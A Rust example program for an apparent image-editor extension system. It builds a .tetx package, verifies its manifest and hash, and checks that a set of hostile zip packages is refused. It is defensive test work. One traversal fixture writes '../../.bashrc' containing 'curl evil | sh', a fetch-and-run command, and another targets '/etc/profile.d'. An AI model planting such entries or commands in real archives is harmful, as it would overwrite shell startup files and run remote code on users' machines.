//! `.tetx` packages (P2.01a, ADR-0025): one written in memory, read back and checked, its
//! SHA-256 the same when its files are; then hostile ones, each refused, with why.
//!
//! Run it with `cargo run --release -p tetera-ext --example tetx`; `-- --smoke` runs it the
//! same, as it is brief. `-- <package.tetx>` checks a package on disk instead, and says
//! whether it is taken, or why not.

use std::io::Cursor;
use std::time::Instant;
use tetera_core::{Error, Result};
use tetera_ext::{Code, Guard, Package, Writer};

#[allow(
    dead_code,
    reason = "the example takes what it needs of the tests' hand-written zips"
)]
#[path = "../src/tests/raw.rs"]
mod raw;

use raw::Raw;

const MANIFEST: &str = r#"id = "org.example.invert"
name = "Invert"
publisher = "Example"
version = "0.1.0"
license = "MIT"
description = "Inverts an image's samples."
extension-api = "^1"
kind = "rust"
permissions = ["gpu"]

[provides]
nodes = ["example.invert"]

[rust]
library = "lib/libinvert.so"
"#;

fn library() -> Vec<u8> {
    let mut bytes = raw::elf(3, 62);
    bytes.resize(64 << 10, 0x90);
    bytes
}

fn package(readme: &str) -> Result<Vec<u8>> {
    let mut writer = Writer::new();
    writer
        .file("manifest.toml", MANIFEST.as_bytes())?
        .file("lib/libinvert.so", &library())?
        .file("README.md", readme.as_bytes())?;
    writer.finish()
}

fn main() -> Result<()> {
    let _smoke = std::env::args().any(|a| a == "--smoke");
    if let Some(path) = std::env::args().skip(1).find(|a| !a.starts_with("--")) {
        return check(&path);
    }
    let began = Instant::now();

    let bytes = package("# Invert\n")?;
    let read = Package::read(Cursor::new(bytes.clone()))?;
    let manifest = read.manifest();
    println!("A package of {} bytes, written in memory:", bytes.len());
    println!(
        "  {} {} by {}, {}: {}",
        manifest.id, manifest.version, manifest.publisher, manifest.license, manifest.description
    );
    println!(
        "  for the extension API {} (this Tetera's is {})",
        manifest.extension_api,
        tetera_ext::EXTENSION_API
    );
    if let Code::Rust { library } = &manifest.code {
        println!("  a Rust library, `{library}`, an x86-64 shared object");
    }
    println!(
        "  provides {:?}; asks for {:?}",
        manifest.provides.names().collect::<Vec<_>>(),
        manifest.permissions
    );
    for entry in read.entries() {
        println!("  {:>8} bytes  {}", entry.size, entry.name);
    }
    println!("  SHA-256 {}", read.sha256_hex());
    let again = Package::read(Cursor::new(package("# Invert\n")?))?;
    let other = Package::read(Cursor::new(package("# Invert, edited\n")?))?;
    ensure(
        again.sha256() == read.sha256(),
        "the same files gave another SHA-256",
    )?;
    ensure(
        other.sha256() != read.sha256(),
        "other files gave the same SHA-256",
    )?;
    println!("  the same files again: the same SHA-256; a README edited: another\n");

    let manifest = Raw::stored("manifest.toml", MANIFEST.as_bytes());
    let lib = Raw::deflated("lib/libinvert.so", &library());
    let with = |more: Vec<Raw>| {
        let mut entries = vec![manifest.clone(), lib.clone()];
        entries.extend(more);
        raw::zip(&entries)
    };
    let mut link = Raw::stored("lib/libc.so", b"/lib/x86_64-linux-gnu/libc.so.6");
    link.mode = 0o120_777;
    let mut secret = Raw::stored("model.bin", b"...");
    secret.flags = 1;
    let mut bad_crc = Raw::stored("model.bin", b"the weights");
    bad_crc.crc ^= 1;
    let newer = MANIFEST.replace("\"^1\"", "\"^2\"");
    let mut arm = raw::elf(3, 183);
    arm.resize(4_096, 0);
    let hostile: Vec<(&str, Vec<u8>, Guard)> = vec![
        (
            "a name climbing out",
            with(vec![Raw::stored("../../.bashrc", b"curl evil | sh")]),
            Guard::Traversal,
        ),
        (
            "an absolute path",
            with(vec![Raw::stored("/etc/profile.d/x.sh", b"")]),
            Guard::Traversal,
        ),
        ("a symbolic link", with(vec![link]), Guard::Link),
        ("an encrypted entry", with(vec![secret]), Guard::Encrypted),
        (
            "a bomb: 16 MiB that says 1 KiB",
            with(vec![
                Raw::deflated("model.bin", &vec![0; 16 << 20]).saying(1_024),
            ]),
            Guard::Overrun,
        ),
        ("a bad checksum", with(vec![bad_crc]), Guard::Checksum),
        (
            "names differing only in case",
            with(vec![
                Raw::stored("README.md", b""),
                Raw::stored("readme.md", b""),
            ]),
            Guard::Duplicate,
        ),
        (
            "10,001 entries",
            with(
                (0..9_999)
                    .map(|n| Raw::stored(&format!("data/{n:04}"), b""))
                    .collect(),
            ),
            Guard::Entries,
        ),
        (
            "two entries saying 3 GiB each",
            with(vec![
                Raw::deflated("a.bin", &[0; 1_024]).saying(3 << 30),
                Raw::deflated("b.bin", &[0; 1_024]).saying(3 << 30),
            ]),
            Guard::Size,
        ),
        (
            "a newer extension API",
            raw::zip(&[Raw::stored("manifest.toml", newer.as_bytes()), lib.clone()]),
            Guard::Api,
        ),
        (
            "a library for AArch64",
            raw::zip(&[manifest.clone(), Raw::deflated("lib/libinvert.so", &arm)]),
            Guard::Platform,
        ),
    ];
    println!("Hostile packages, each refused before a byte is written:");
    for (what, bytes, guard) in hostile {
        match Package::read(Cursor::new(bytes)) {
            Ok(_) => return Err(Error::internal(format!("{what}: taken"))),
            Err(refusal) => {
                ensure(
                    refusal.guard == guard,
                    &format!("{what}: refused by {:?}, not {guard:?}", refusal.guard),
                )?;
                println!("  {what}: {:?}, {refusal}", refusal.guard);
            }
        }
    }
    println!("\nIn {:.2} s.", began.elapsed().as_secs_f64());
    Ok(())
}

/// A package on disk, checked: its manifest and SHA-256, or why it is refused.
fn check(path: &str) -> Result<()> {
    let file = std::fs::File::open(path).map_err(|e| Error::not_found(format!("{path}: {e}")))?;
    match Package::read(file) {
        Ok(package) => {
            let manifest = package.manifest();
            println!(
                "{path}: taken, {} {} ({:?}), {} entries, {} bytes unpacked",
                manifest.id,
                manifest.version,
                manifest.code.kind(),
                package.entries().len(),
                package.unpacked()
            );
            println!("SHA-256 {}", package.sha256_hex());
        }
        Err(refusal) => println!("{path}: refused, {:?}: {refusal}", refusal.guard),
    }
    Ok(())
}

fn ensure(ok: bool, what: &str) -> Result<()> {
    if ok {
        Ok(())
    } else {
        Err(Error::internal(what.to_owned()))
    }
}
